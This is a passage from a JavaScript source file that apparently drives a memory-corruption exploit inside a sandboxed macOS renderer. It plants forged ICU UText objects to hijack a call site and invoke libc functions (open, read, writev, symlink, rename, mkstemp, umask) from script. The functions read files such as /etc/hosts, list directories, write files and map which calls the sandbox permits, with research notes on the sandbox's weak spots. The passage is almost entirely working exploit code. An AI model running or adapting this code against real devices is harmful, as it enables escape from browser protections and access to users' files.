          return { name: name, slot: slotS, target: null, mode: "measured",
                   S: "0x" + S.toString(16),
                   qword: q == null ? null : "0x" + q.toString(16),
                   masked: mq == null ? null : "0x" + mq.toString(16),
                   measured: mq == null ? null : "0x" + mq.toString(16),
                   want: null, ok: mok, inSys: !!SQ[name] };
        }
        var tgtS = "0x" + BigInt(d.target).toString(16);
        return { name: name, slot: slotS, target: tgtS, mode: "static",
                 S: "0x" + S.toString(16),
                 qword: q == null ? null : "0x" + q.toString(16),
                 masked: q == null ? null : "0x" + (q & m).toString(16),
                 want: "0x" + (BigInt(d.target) + S).toString(16),
                 ok: q != null && (q & m) === (BigInt(d.target) + S),
                 inSys: !!SQ[name] };
      }),
      parseDirents: safe(function (bytes, size, opts) {
        if (!bytes || typeof bytes.length !== "number") return { e: "bytes" };
        var r = parseDirentBytes(bytes, size, opts);
        return { entries: r.entries, count: r.entries.length,
                 raw: r.raw, used: r.used };
      }),
      parseStatfs: safe(function (bytes, opts) {
        if (!bytes || typeof bytes.length !== "number") return { e: "bytes" };
        return parseStatfsBytes(bytes, opts || {});
      }),
      opendir: safe(function (path) {
        if (!SQ._readdir) return { e: "slot:_readdir" };
        if (!SQ._open) return { e: "slot:_open" };
        if (path == null) return { e: "path" };
        var p = String(path);
        var st = sys.stat64(p);
        if ((!st || st.e) && !/\/$/.test(p)) {
          var st2 = sys.stat64(p + "/");
          if (st2 && !st2.e) { p = p + "/"; st = st2; }
        }
        if (!st || st.e) return { e: "absent", path: p, why: st || null };
        var mode = parseInt(String(st.mode || "0").replace(/^0o/, ""), 8);
        if ((mode & 0o170000) !== 0o040000)
          return { e: "notdir", path: p, mode: st.mode };
        var op = sys.probe(p, 0x1000000, { keep: 1 });
        if (!op || op.e) return op || { e: "nofd" };
        if (!op.fds || !op.fds.length) return { e: "nofd", path: p };
        var keep = op.fd, j;
        for (j = 1; j < op.fds.length; j++) {
          pivot("_close", BigInt(op.fds[j]), 1n);
          delete OWNED[op.fds[j]];
        }
        delete OWNED[keep];               /* owned by the DIR handle, not sys.close */
        var id = nextDir++;
        DIRS[id] = { id: id, path: p, fd: keep, ino: st.ino,
                     batches: 0, lastBasep: null, lastSize: 0 };
        return { id: id, dir: id, handle: id, path: p, fd: keep,
                 ino: st.ino, nm: op.fds.length, closed: op.fds.length - 1 };
      }),
      readdir: safe(function (id, opts) {
        var hd = DIRS[Number(id)];
        if (!hd) return { e: "dir", note: "no such directory handle (closed?)" };
        return doReaddir(hd.fd, hd, opts);
      }),
      readdirFd: safe(function (fd, opts) {
        fd = Number(fd);
        if (!isFinite(fd)) return { e: "fd" };
        return doReaddir(fd, null, opts);
      }),
      closedir: safe(function (id) {
        var hd = DIRS[Number(id)];
        if (!hd) return { e: "dir", note: "no such directory handle (closed?)" };
        var r = pivot("_close", BigInt(hd.fd), 1n);
        if (r.e) return r;
        delete DIRS[Number(id)];
        delete OWNED[hd.fd];
        return { closed: true, dir: hd.id, fd: hd.fd };
      }),
      listdir: safe(function (path, opts) {
        opts = opts || {};
        var od = sys.opendir(path);
        if (od.e) return od;
        var entries = [], batches = 0, done = false, gap = 0;
        var maxB = Math.min(Math.max(1, (opts.maxBatches | 0) || 64), 256);
        try {
          while (!done && batches < maxB) {
            var r = sys.readdir(od.id, opts);
            if (r.e) return r;
            batches++;
            if (r.gap) gap = 1;
            for (var i = 0; i < r.entries.length; i++)
              entries.push(r.entries[i]);
            done = !!r.done;
            if (!done && r.count === 0 && r.raw === 0) break;
          }
        } finally {
          sys.closedir(od.id);
        }
        var out = { path: od.path, entries: entries, count: entries.length,
                    batches: batches, done: done, gap: gap };
        if (!done) out.truncated = true;
        return out;
      }),
      geteuid: safe(function () { var r = identity("_geteuid"); return r.e ? r : r.of; }),
      getuid: safe(function () { var r = identity("_getuid"); return r.e ? r : r.of; }),
      getgid: safe(function () { var r = identity("_getgid"); return r.e ? r : r.of; }),
      getegid: safe(function () { var r = identity("_getegid"); return r.e ? r : r.of; }),
      id: safe(function () {
        var out = {}, k, r, names = ["_geteuid", "_getuid", "_getgid", "_getegid"];
        for (k = 0; k < names.length; k++) {
          r = identity(names[k]);
          if (r.e) { out[names[k]] = r; break; }
          out[names[k]] = r.of;
        }
        return out;
      }),
      stat64: safe(function (path) {
        return statVia("_stat64", path);
      }),
      /* lstat64 (RESEARCH.md §4.4.2): the ls1 cell -- the same struct/readback
         as stat64 (for a non-link the answers are identical; the CELL proof
         is the point).  The slot is graceful: 24A446 tables and both
         24A437 tables carry it. */
      lstat64: safe(function (path) {
        return statVia("_lstat64", path);
      }),
      fstat64: safe(function (fd) {
        for (var i = 0; i < 18; i++) T2[i] = mkf(SENT);
        var r = pivot("_fstat64", BigInt(fd), B);
        if (r.e) return r;
        var d = decodeStat();
        return d || { e: "absent", note: "fd " + fd + ": fstat failed (closed?)" };
      }),
      getcwd: safe(function () {
        /* the zeroing rides the prep hook (AFTER fresh's fill, SUBQ-SYS-
           AUDIT 2.1) -- the old pre-fill was wiped by the fill; a failed
           getcwd then decoded the AB fill as a path */
        var r = pivot("_getcwd", h + 0x300n, 0x400n, ABF,
                      function () {
                        for (var z = 96; z < 224; z++) C[z] = mkf(0n);
                      });
        if (r.e) return r;
        var out = [], i, trunc = false;
        for (i = 96; i < 224; i++) {
          var q = (typeof C[i] === "number") ? bits(C[i]) : null;
          if (q == null) break;
          var done = false;
          for (var j = 0; j < 8; j++) {
            var b = Number((q >> BigInt(8 * j)) & 0xffn);
            if (b === 0) { done = true; break; }
            if (out.length < 255) out.push(b); else trunc = true;
          }
          if (done) break;
        }
        if (!out.length) return { e: "empty", note: "getcwd wrote nothing (errno?)" };
        var s = "";
        for (i = 0; i < out.length; i++) s += String.fromCharCode(out[i]);
        /* 2.13: a PluginKit tmp cwd IS the writable directory -- record it
           (status().tmp reported it as a constant string before) */
        try { if (TMPRE.test(s + "/")) tmpRoot = s; } catch (e) {}
        return trunc ? { path: s, truncated: true } : s;
      }),
      /* F3/F5 (RESEARCH.md / RESEARCH.md): the CONTAINING shape's
         sink is washed (ucstrTextAccess stores 0 over every w0), and the
         measured ac_cfd of=0 on an absent path has a second cause: the
         UChars provider's clone is a FRESH UText, so the plant does not
         reach it and first() calls the real mapNativeIndexToUTF16(0).
         of=0 is UNPROVEN, never ALLOWED.  Decode only a DENIED
         (of=0xffffffff); everything else is UNPROVEN and the acw_*
         capability probes are the real answers.  mode must be given
         explicitly (a missing mode is an error, not F_OK). */
      access: safe(function (path, mode) {
        if (arguments.length < 2 || mode === undefined || mode === null)
          return { e: "mode", note: "access(path, mode) needs the mode " +
                   "explicitly (0 = F_OK); W/R/X need the capability " +
                   "probes: sys.probe(path, flags)" };
        mode = mode | 0;
        if (mode !== 0) return { e: "mode", note: "first() pins x1=0 (F_OK); W/R/X need the capability probes: sys.probe(path, flags)" };
        var r = accessFOK(path);
        if (r.e) return r;
        return { of: r.of, ck2: r.ck2, of0: r.of0,
                 decoded: r.of === 4294967295 ? "DENIED" : "UNPROVEN",
                 note: "the first() sink is washed on this build (F5): " +
                       "of=0 is NOT an allow; sys.probe is the real answer" };
      }),
      probe: safe(function (path, flags, opts) {
        opts = opts || {};
        var fl = BigInt(flags);
        /* O_TRUNC destroys content on any writable file: refused unless
           the same gates as O_CREAT (the tmp) are satisfied */
        if ((fl & 0x400n) && !(opts.create && guard(path)))
          return { e: "guard", note: "O_TRUNC refused: pass opts.create and a container-tmp path" };
        if ((fl & 0x200n) && !opts.create) return { e: "guard", note: "O_CREAT refused: pass opts.create and a container-tmp path" };
        if (opts.create && !guard(path)) return { e: "guard", note: "create is limited to the PluginKit container tmp" };
        if (fl === 0n) return { e: "x1zero", note: "O_RDONLY is 0: pass O_CLOEXEC 0x1000000 (the same access mode, a store that lands)" };
        var b = encU8(path);
        var f = fresh(ABF, function () { applyQ(stageQ(b, 64)); });
        if (!f) return { e: "plant" };
        /* the PIVOT shape: the site-N callee is the PIVOT, *(ut+0) is
           _open's slot qword, *(ut+8) is the STAGED path address (any
           length; the 15-byte header cannot hold it) */
        T[4] = mkf(PVT_Q);
        if (R(Q + 0x20n) !== PVT_Q) return { e: "tab" };
        var c = R(f.u + 0x28n) & 0xffffffffn;
        if (!V(f.u + 0x10n, fl) || !V(f.u + 0x00n, SQ._open) ||
            !V(f.u + 0x08n, h + 0x200n)) return { e: "plant" };
        try { f.t.next(); } catch (x) {}
        var ino = null;
        var st = sys.stat64(path);
        if (st && !st.e) ino = BigInt(st.ino);
        if (ino == null)
          return { e: "absent", denied: null,
                   note: "open() produced no file: the path is absent (a " +
                         "create without O_CREAT, or the create was " +
                         "refused) -- not a capability answer" };
        var m = scan(ino);
        if (m == null) return { e: "scan" };
        if (!m.length) return { e: "nofd", denied: true, note: "open(" + path + ", 0x" + fl.toString(16) + ") refused: sandbox or mode" };
        /* EVERY matched fd is returned (the open burst creates k) -- the
           old shape exposed only m[0] and leaked m[1..] permanently */
        var out = { denied: false, fd: m[0], fds: m, nm: m.length,
                    ino: "0x" + ino.toString(16) };
        var k;
        for (k = 0; k < m.length; k++) OWNED[m[k]] = 1;
        if (!opts.keep) {
          for (k = 0; k < m.length; k++) { pivot("_close", BigInt(m[k]), 1n); delete OWNED[m[k]]; }
          out.closed = m.length;
        }
        return out;
      }),
      open: safe(function (path, flags, opts) {
        return sys.probe(path, flags, Object.assign({ keep: 1 }, opts || {}));
      }),
      /* fd OWNERSHIP (RESEARCH.md §4.4.2 2.11): close/lseek/read/write refuse
         descriptors this API did not open -- the renderer's own fds are
         never touched. */
      close: safe(function (fd) {
        fd = Number(fd);
        if (!OWNED[fd]) return { e: "fd", note: "close refuses descriptors this API did not open" };
        var i;
        for (i = 0; i < 18; i++) T2[i] = mkf(SENT);
        /* fstat BEFORE the close: a non-sentinel ino proves the fd existed
           (the old form reported closed:true for an fd that never was) */
        var pre = pivot("_fstat64", BigInt(fd), B);
        if (pre.e) return pre;
        var ino0 = el(1);
        if (ino0 == null || ino0 === SENT)
          return { e: "fd", note: "fd " + fd + " does not exist (fstat before close)" };
        var r = pivot("_close", BigInt(fd), 1n);   /* x1 ignored by close; 1n lands */
        if (r.e) return r;
        for (i = 0; i < 18; i++) T2[i] = mkf(SENT);
        var r2 = pivot("_fstat64", BigInt(fd), B);
        if (r2.e) return r2;
        var q = el(1);
        var closed = q != null && q === SENT;
        if (closed) delete OWNED[fd];
        return { closed: closed, n: r.n };
      }),
      adoptFd: safe(function (fd, opts) {
        fd = Number(fd);
        if (!isFinite(fd) || (fd | 0) !== fd || fd < 0)
          return { e: "fd", note: "adoptFd needs a non-negative integer fd" };
        var st = sys.fstat64(fd);
        if (!st || st.e)
          return { e: "fd", note: "adoptFd: fstat64(" + fd + ") failed (closed or bad fd)" };
        opts = opts || {};
        if (opts.ino != null && String(opts.ino) !== String(st.ino))
          return { e: "verify", fd: fd, ino: st.ino, want: String(opts.ino) };
        OWNED[fd] = 1;
        return { adopted: true, fd: fd, ino: st.ino, size: st.size,
                 mode: st.mode, n: 0,
                 note: "fd verified by fstat64 and claimed into OWNED" };
      }),
      read: safe(function (fd, n) {
        fd = Number(fd);
        if (!OWNED[fd]) return { e: "fd", note: "read refuses descriptors this API did not open" };
        n = Math.min(Math.max(1, n | 0), 96);
        var bytes = [], offs = [], cum = 0, i;
        /* the sentinels are FULL-QWORD (never a real byte) and ride the
           prep hook (AFTER fresh's fill) */
        var prep = function () {
          for (var z = 0; z < 128; z++) C[864 + z] = mkf(SENT);
        };
        for (i = 0; i < n; i++) {
          /* the dst is QWORD-ALIGNED: the kernel's 1 byte lands in that
             qword's low byte (little-endian), which the element read sees */
          var r = pivot("_read", BigInt(fd), h + 0x1B00n + 8n * BigInt(i),
                        ABF, prep);
          if (r.e) return r;
          /* the burst count moves the fd offset k bytes EVERY call, even
             when this dst keeps no byte -- cum advances before the branch
             (the old skip desynced every later offset) */
          cum += r.n;
          var q = (typeof C[864 + i] === "number") ? bits(C[864 + i]) : null;
          if (q == null || q === SENT) { offs.push(-1); continue; }
          bytes.push(Number(q & 0xffn));
          offs.push(cum - 1);
        }
        var hex = "";
        for (i = 0; i < bytes.length; i++) hex += ("0" + bytes[i].toString(16)).slice(-2);
        return { bytes: bytes, hex: hex, offs: offs, from: 0, note: "offs are file offsets from the fd\u2019s position at the call" };
      }),
      write: safe(function (fd, data) {
        fd = Number(fd);
        if (!OWNED[fd]) return { e: "fd", note: "write refuses descriptors this API did not open" };
        var b = encU8(data), i, n = 0;
        /* the staged byte rides the prep hook (the fill wipes anything
           written earlier), ONE byte per call, re-staged every call */
        for (i = 0; i < b.length && i < 128; i++) {
          var byte = b[i];
          var prep = function () {
            C[64] = mkf(BigInt(byte));            /* h+0x200: the byte */
          };
          var r = pivot("_write", BigInt(fd), h + 0x200n, ABF, prep);
          if (r.e) return r;
          n += r.n;   /* the burst length (the byte lands k times) */
        }
        /* the honest count: the fd's offset moved by the bytes written */
        var st = sys.fstat64(fd);
        var wrote = (st && !st.e) ? st.size : null;
        return { n: n, bursts: i, note: "n is the call count; the byte per call lands k times (the walk) -- verify the content with fstat64" ,
                 size: wrote };
      }),
      lseek: safe(function (fd, delta) {
        fd = Number(fd);
        if (!OWNED[fd]) return { e: "fd", note: "lseek refuses descriptors this API did not open" };
        delta = BigInt(delta);
        if (delta < 0n) return { e: "negative", note: "a negative qword is a NaN double: write64Any refuses it; SEEK_CUR only, forward" };
        if (delta === 0n) return { n: 0, skipped: 1, note: "a zero lseek is a zero store (dropped): the offset is unchanged by definition" };
        var r = pivot("_lseek", BigInt(fd), delta);
        if (r.e) return r;
        return { n: r.n };
      }),
      /* /dev/urandom = the getentropy capability (no callable _getentropy
         slot): stat + open(O_CLOEXEC) + n read ops + close-ALL (every fd
         the open burst created -- the old loop closed op.fd nm times,
         which is one fd nm times). */
      urandom: safe(function (n) {
        n = Math.min(Math.max(1, n | 0), 64);
        var st = sys.stat64("/dev/urandom");
        if (st.e) return st;
        var op = sys.probe("/dev/urandom", 0x1000000, { keep: 1 });
        if (op.e) return op;
        var rd = sys.read(op.fd, n);
        var k;
        for (k = 0; k < op.fds.length; k++) pivot("_close", BigInt(op.fds[k]), 1n);
        if (rd.e) return rd;
        return { hex: rd.hex, bytes: rd.bytes, offs: rd.offs,
                 closed: op.fds.length };
      }),
      /* /etc/hosts: the content is SAMPLED (x2=1 pins one captured byte per
         burst at file offset cum(K)-1, cum = the MEASURED burst sum -- the
         old (i+1)*27 hard-coded the burst).  The sentinel is full-qword
         and rides the prep hook; the read stops at EOF (the size). */
      hosts: safe(function (maxOps) {
        var ops = Math.min(Math.max(1, maxOps | 0), 96);
        var st = sys.stat64("/etc/hosts");
        if (st.e) return st;
        var op = sys.probe("/etc/hosts", 0x1000000, { keep: 1 });
        if (op.e) return op;
        var samples = [], i, k, r, cum = 0;
        var prep = function () {
          for (var z = 0; z < 128; z++) C[864 + z] = mkf(SENT);
        };
        for (i = 0; i < ops; i++) {
          r = pivot("_read", BigInt(op.fd), h + 0x1B00n + 8n * BigInt(i),
                    ABF, prep);
          if (r.e) break;
          cum += r.n;
          var q = (typeof C[864 + i] === "number") ? bits(C[864 + i]) : null;
          if (q == null || q === SENT) continue;          /* no byte this op */
          if (cum - 1 >= st.size) break;                  /* EOF (the size) */
          samples.push({ off: cum - 1,
                         ch: String.fromCharCode(Number(q & 0xffn)) });
        }
        for (k = 0; k < op.fds.length; k++) pivot("_close", BigInt(op.fds[k]), 1n);
        return { size: st.size, ino: st.ino, samples: samples,
                 closed: op.fds.length };
      }),
      unlink: safe(function (path) {
        return mutate("unlink", path);
      }),
      mkdir: safe(function (path, mode) {
        return mutate("mkdir", path, mode | 0);
      }),
      rmdir: safe(function (path) {
        return mutate("rmdir", path);
      }),
      chmod: safe(function (path, mode) {
        return mutate("chmod", path, mode | 0);
      }),
      /* ---- nc128: RESEARCH.md _umask + RESEARCH.md _symlink -------------------------
         _umask(mode_t) -> the PREVIOUS mask.  Site N discards the return, so
         the mask in force is unreadable; the call only SETS it, and a mask
         can only clear permission bits from what the creator asked for.  The
         zero store is dropped by the primitives (prims 77-79), so umask(0)
         -- the one value that could RELAX an inherited mask -- is refused
         here rather than silently called with a stale x0.  Verification is
         the mode of a node created afterwards (oe16Live does the matrix). */
      umask: safe(function (mask) {
        if (!SQ._umask) return { e: "slot:_umask" };
        if (mask === undefined || mask === null) return { e: "mask",
          note: "the current mask is unreadable (the return is discarded): " +
                "pass the mask to SET, or use oe16Live's created-node modes" };
        if (typeof mask === "string") mask = parseInt(mask.replace(/^0o/, ""), 8);
        mask = Number(mask);
        if (!isFinite(mask)) return { e: "mask" };
        mask = (mask | 0) & 0o7777;
        if (mask === 0) return { e: "x0zero",
          note: "umask(0) is unreachable in this call shape: a zero x0 store " +
                "is dropped, so the call would use a stale x0 (prims 77-79)" };
        var r = pivot("_umask", BigInt(mask), 1n);
        if (r.e) return r;
        return { kind: "umask", mask: "0o" + mask.toString(8), n: r.n,
                 note: "set only; the previous mask is the discarded return" };
      }),
      /* _symlink(target, path): x0 = the staged TARGET (h+0x200), x1 = the
         staged LINK path (h+0x300) -- the rename shape with the argument
         order of symlink(2).  The link path is guarded (it is the write);
         the target is an opaque string (it may point outside the tmp -- the
         link is just a name until something follows it).  The int return is
         discarded, so success is lstat64's S_IFLNK; a sandbox denial is
         indistinguishable from any other failure (no node, no errno). */
      symlink: safe(function (target, path) {
        if (!SQ._symlink) return { e: "slot:_symlink" };
        if (target == null || path == null) return { e: "arg" };
        var t = String(target), p = String(path);
        if (!t.length || t.indexOf("\0") >= 0) return { e: "target" };
        if (!guard(p)) return { e: "guard", note: "the LINK path is limited to the PluginKit container tmp" };
        var pre = sys.lstat64(p);
        if (pre && !pre.e) return { e: "exists", path: p, pre: pre,
          note: "refusing to call symlink on an existing name (EEXIST is " +
                "unobservable here; a second call would prove nothing)" };
        var bt = encU8(t), bl = encU8(p);
        if (bt.length > 500 || bl.length > 500) return { e: "len" };
        var f = fresh(ABF, function () {
          applyQ(stageQ(bt, 64));
          applyQ(stageQ(bl, 96));
        });
        if (!f) return { e: "plant" };
        T[4] = mkf(PVT_Q);
        if (R(Q + 0x20n) !== PVT_Q) return { e: "tab" };
        if (!V(f.u + 0x10n, h + 0x300n) || !V(f.u + 0x00n, SQ._symlink) ||
            !V(f.u + 0x08n, h + 0x200n)) return { e: "plant" };
        var c0 = R(f.u + 0x28n) & 0xffffffffn;
        try { f.t.next(); } catch (x) {}
        var callN = Number((R(f.u + 0x28n) & 0xffffffffn) - c0);
        var link = sys.lstat64(p);
        var lm = (link && !link.e && link.mode)
          ? (parseInt(String(link.mode).replace(/^0o/, ""), 8) & 0o170000) : 0;
        var made = lm === 0o120000;
        var follow = made ? sys.stat64(p) : null;
        var rl = made ? sys.readlink(p) : null;
        return { kind: "symlink", target: t, path: p, created: made,
                 link: link && !link.e ? link : null,
                 follow: follow && !follow.e ? follow : null,
                 readlink: rl, n: callN,
                 note: made ? "lstat64 reports S_IFLNK: the call created the link" :
                   "no link node appeared: the syscall was denied or failed " +
                   "(the int return is discarded by site N, so the errno is " +
                   "not observable from here)" };
      }),
      /* ---- the SR6 calls (RESEARCH.md §4.4.2 + the SYSCALLS2 corrections) ---
         readlink: the 1-BYTE probe (RESEARCH.md §4.4.2: the rung pins x2=1 --
         the chunkNativeLimit claim was WRONG).  At most ONE target byte
         lands in the buf's first qword, low byte.  A surviving sentinel =
         nothing written = not a link (a dir answers EINVAL). */
      readlink: safe(function (path) {
        if (!SQ._readlink) return { e: "slot:_readlink" };
        var b = encU8(path);
        var staged = b.length > 15;
        var prep = function () {
          C[96] = mkf(SENT);
          if (staged) applyQ(stageQ(b, 64));
        };
        var r = staged ? pivot("_readlink", h + 0x200n, h + 0x300n, ABF, prep)
                       : direct("_readlink", path, h + 0x300n, ABF, prep);
        if (r.e) return r;
        var q = (typeof C[96] === "number") ? bits(C[96]) : null;
        if (q == null || q === SENT)
          return { linked: false, note: "nothing written: a dir (EINVAL) " +
                    "or the call failed (the sentinel survived)" };
        var by = Number(q & 0xffn);
        return { linked: true, ch: (by >= 32 && by < 127)
                  ? String.fromCharCode(by) : null,
                 byte: by, note: "the x2=1 pin: ONE target byte -- the " +
                    "full target is NOT readable through this rung" };
      }),
      /* writev: THE write capability -- the sandbox ALLOWS writev where
         the plain write is DENIED on Air (RESEARCH.md §4.4.2).  The shape is
         exact: x0 = fd, x1 = the iovec pointer (aimable), x2 = iovcnt
         PINNED to 1 by the rung -- which is exactly iovcnt=1.  The iovec
         {base, len} rides h+0x400 (C[128..129]), the string h+0x500
         (C[160..]); verified through the fstat size.  OWNED fds only. */
      writev: safe(function (fd, data) {
        fd = Number(fd);
        if (!OWNED[fd]) return { e: "fd", note: "writev refuses descriptors this API did not open" };
        if (!SQ._writev) return { e: "slot:_writev" };
        var b = encU8(String(data == null ? "" : data).slice(0, 256));
        if (!b.length) return { e: "len", note: "writev needs at least one byte" };
        var st0 = sys.fstat64(fd);
        if (st0.e) return st0;
        var prep = function () {
          /* the string at h+0x500, 8 bytes per qword (the NUL included) */
          for (var q = 0; q < b.length + 1; q += 8) {
            var w = 0n;
            for (var j = 0; j < 8; j++)
              w |= BigInt(q + j < b.length ? b[q + j] : 0) << BigInt(8 * j);
            C[160 + (q >> 3)] = mkf(w);
          }
          /* the iovec at h+0x400: {base = h+0x500, len = b.length} */
          C[128] = mkf(h + 0x500n);
          C[129] = mkf(BigInt(b.length));
        };
        var r = pivot("_writev", BigInt(fd), h + 0x400n, ABF, prep);
        if (r.e) return r;
        var st1 = sys.fstat64(fd);
        if (!st1 || st1.e) return { ok: false, n: r.n };
        var wrote = st1.size - st0.size;
        return { ok: wrote > 0, wrote: wrote, size: st1.size,
                 len: b.length, n: r.n,
                 note: "iovcnt=1 (the rung pins x2 -- exactly iovcnt=1); " +
                    "the sandbox ALLOWS writev (the plain write is the " +
                    "DENIED one on Air)" };
      }),
      /* mkstemp: the kernel renders the XXXXXX suffix INTO the staged
         template (h+0x200) -- the readback is the name.  FULL chain (the
         API has no byte cap): stat64 the rendered name, fd-scan 3..40 by
         ino, keep m[0] OWNED, close m[1..].  The burst is self-limiting:
         call 2+ see a buffer with no XXXXXX and answer EINVAL. */
      mkstemp: safe(function (tmpl) {
        if (!SQ._mkstemp) return { e: "slot:_mkstemp" };
        /* the DEFAULT is the DISCOVERED container tmp (getcwd records it) --
           /private/tmp is a DIFFERENT capability (the row probes it; the
           guard refuses it here because the destructive registry is the
           container tmp) */
        if (tmpl === undefined || tmpl === null) {
          if (!tmpRoot) return { e: "notmp", note: "no container tmp discovered: run sys.getcwd() in the container tmp first (or pass a PluginKit tmp template)" };
          tmpl = tmpRoot + "/ncmkXXXXXX";
        }
        if (!guard(tmpl)) return { e: "guard", note: "mkstemp is limited to the container tmp" };
        if (!/X{6}$/.test(tmpl)) return { e: "tmpl", note: "the template must end in XXXXXX (the kernel replaces exactly those 6)" };
        var b = encU8(tmpl);
        var f = fresh(ABF, function () { applyQ(stageQ(b, 64)); });
        if (!f) return { e: "plant" };
        T[4] = mkf(PVT_Q);
        if (R(Q + 0x20n) !== PVT_Q) return { e: "tab" };
        if (!V(f.u + 0x10n, 1n) || !V(f.u + 0x00n, SQ._mkstemp) ||
            !V(f.u + 0x08n, h + 0x200n)) return { e: "plant" };
        try { f.t.next(); } catch (x) {}
        var nm = "";
        for (var z = 64; z < 96; z++) {
          var q = (typeof C[z] === "number") ? bits(C[z]) : null;
          if (q == null) break;
          var done = false;
          for (var j = 0; j < 8; j++) {
            var ch = Number((q >> BigInt(8 * j)) & 0xffn);
            if (ch === 0) { done = true; break; }
            nm += String.fromCharCode(ch);
          }
          if (done) break;
        }
        if (/X{6}$/.test(nm)) return { e: "unrendered", denied: true, path: nm,
          note: "the template survived: mkstemp refused (sandbox or mode) -- Air expects this" };
        var st = sys.stat64(nm);
        if (st.e) return { e: "stat", path: nm, why: st };
        var m = scan(BigInt(st.ino));
        if (m == null) return { e: "scan" };
        if (!m.length) return { e: "nofd", path: nm, note: "the file exists but no fd matched" };
        var k;
        for (k = 1; k < m.length; k++) pivot("_close", BigInt(m[k]), 1n);
        OWNED[m[0]] = 1;
        return { fd: m[0], fds: m, path: nm, ino: st.ino,
                 closed: m.length - 1 };
      }),
      /* mkdtemp: the same render, no fd (the _mkdtemp slot: the 24A446
         tables; elsewhere {e:'slot'} -- graceful). */
      mkdtemp: safe(function (tmpl) {
        if (!SQ._mkdtemp) return { e: "slot:_mkdtemp" };
        if (tmpl === undefined || tmpl === null) {
          if (!tmpRoot) return { e: "notmp", note: "no container tmp discovered: run sys.getcwd() in the container tmp first" };
          tmpl = tmpRoot + "/ncdXXXXXX";
        }
        if (!guard(tmpl)) return { e: "guard", note: "mkdtemp is limited to the container tmp" };
        if (!/X{6}$/.test(tmpl)) return { e: "tmpl", note: "the template must end in XXXXXX" };
        var b = encU8(tmpl);
        var f = fresh(ABF, function () { applyQ(stageQ(b, 64)); });
        if (!f) return { e: "plant" };
        T[4] = mkf(PVT_Q);
        if (R(Q + 0x20n) !== PVT_Q) return { e: "tab" };
        if (!V(f.u + 0x10n, 1n) || !V(f.u + 0x00n, SQ._mkdtemp) ||
            !V(f.u + 0x08n, h + 0x200n)) return { e: "plant" };
        try { f.t.next(); } catch (x) {}
        var nm = "";
        for (var z = 64; z < 96; z++) {
          var q = (typeof C[z] === "number") ? bits(C[z]) : null;
          if (q == null) break;
          var done = false;
          for (var j = 0; j < 8; j++) {
            var ch = Number((q >> BigInt(8 * j)) & 0xffn);
            if (ch === 0) { done = true; break; }
            nm += String.fromCharCode(ch);
          }
          if (done) break;
        }
        if (/X{6}$/.test(nm)) return { e: "unrendered", denied: true, path: nm,
          note: "the template survived: mkdtemp refused (sandbox or mode)" };
        return { path: nm };
      }),
      /* rename: TWO staged paths -- x0 = from (h+0x200), x1 = to (h+0x300,
         a planted qword: the same channel the mutators use for the mode).
         BOTH ends guarded; the destination must NOT exist (rename would
         silently replace it); verified by the stat pair. */
      rename: safe(function (from, to) {
        if (!SQ._rename) return { e: "slot:_rename" };
        if (!guard(from) || !guard(to)) return { e: "guard", note: "rename is limited to the container tmp (both ends)" };
        var pre = sys.stat64(to);
        if (pre && !pre.e) return { e: "exists", note: "the destination exists: rename would silently replace it" };
        var before = sys.stat64(from);
        var bf = encU8(from), bt = encU8(to);
        var f = fresh(ABF, function () {
          applyQ(stageQ(bf, 64));
          applyQ(stageQ(bt, 96));
        });
        if (!f) return { e: "plant" };
        T[4] = mkf(PVT_Q);
        if (R(Q + 0x20n) !== PVT_Q) return { e: "tab" };
        if (!V(f.u + 0x10n, h + 0x300n) || !V(f.u + 0x00n, SQ._rename) ||
            !V(f.u + 0x08n, h + 0x200n)) return { e: "plant" };
        try { f.t.next(); } catch (x) {}
        var after = sys.stat64(to);
        return { ok: !!(after && !after.e), from: from, to: to,
                 before: before && !before.e ? before : null,
                 after: after && !after.e ? after : null };
      }),
      /* fchmod / ftruncate / fcntl: OWNED fds only (2.11); x1 is the
         mode / len / cmd.  A ZERO x1 is a dropped store -- fchmod(fd,0)
         and ftruncate(fd,0) are refused with the note (unreachable in
         this shape).  Each verifies through a real fstat readback. */
      fchmod: safe(function (fd, mode) {
        fd = Number(fd);
        if (!OWNED[fd]) return { e: "fd", note: "fchmod refuses descriptors this API did not open" };
        if (!SQ._fchmod) return { e: "slot:_fchmod" };
        if (mode === undefined || mode === null) return { e: "mode", note: "fchmod(fd, mode)" };
        mode = BigInt(mode | 0);
        if (mode <= 0n) return { e: "x1zero", note: "a zero/negative mode store is dropped or a NaN double: pass the perms explicitly (0o400 minimum)" };
        var st0 = sys.fstat64(fd);
        if (st0.e) return st0;
        var r = pivot("_fchmod", BigInt(fd), mode);
        if (r.e) return r;
        var st1 = sys.fstat64(fd);
        if (!st1 || st1.e) return { ok: false, mode: null, n: r.n };
        /* decodeStat's mode is "0o" + octal -- parseInt(s, 8) stops at the
           'o' (the 0 want made every fchmod read as a no-op) */
        var m0 = parseInt(String(st0.mode).replace(/^0o/, ""), 8);
        var m1 = parseInt(String(st1.mode).replace(/^0o/, ""), 8);
        var want = (m0 & 0o777000) | Number(mode & 0o7777n);
        return { ok: m1 === want, mode: st1.mode, n: r.n };
      }),
      ftruncate: safe(function (fd, len) {
        fd = Number(fd);
        if (!OWNED[fd]) return { e: "fd", note: "ftruncate refuses descriptors this API did not open" };
        if (!SQ._ftruncate) return { e: "slot:_ftruncate" };
        len = BigInt(len | 0);
        if (len <= 0n) return { e: "x1zero", note: "ftruncate-to-0 is unreachable (a zero x1 store is dropped) and a negative qword is a NaN double the primitives refuse" };
        var r = pivot("_ftruncate", BigInt(fd), len);
        if (r.e) return r;
        var st = sys.fstat64(fd);
        return { ok: !!(st && !st.e && st.size === Number(len)),
                 size: st && !st.e ? st.size : null, n: r.n };
      }),
      /* ---- nc127: OE-01 statfs/fstatfs + OE-02 dup + OE-03 mkpath ------- */
      statfs: safe(function (path, opts) {
        if (!SQ._statfs) return { e: "slot:_statfs" };
        if (path == null) return { e: "path" };
        opts = opts || {};
        var p = String(path);
        if (p.indexOf("\0") >= 0) return { e: "path" };
        var pb = encU8(p);
        if (!pb.length || pb.length > 500) return { e: "len" };
        var r = pivot("_statfs", h + 0x200n, h + 0x1000n, ABF,
                      statfsBufferPrep(pb));
        if (r.e) return r;
        var d = parseChunkStatfs(opts.raw ? { raw: true } : null);
        if (!statfsDecodeOk(d)) return { e: "failed", path: p, n: r.n,
          note: "statfs wrote nothing (the path is absent or the call was denied)" };
        d.path = p; d.n = r.n;
        return d;
      }),
      fstatfs: safe(function (fd, opts) {
        if (!SQ._fstatfs) return { e: "slot:_fstatfs" };
        fd = Number(fd);
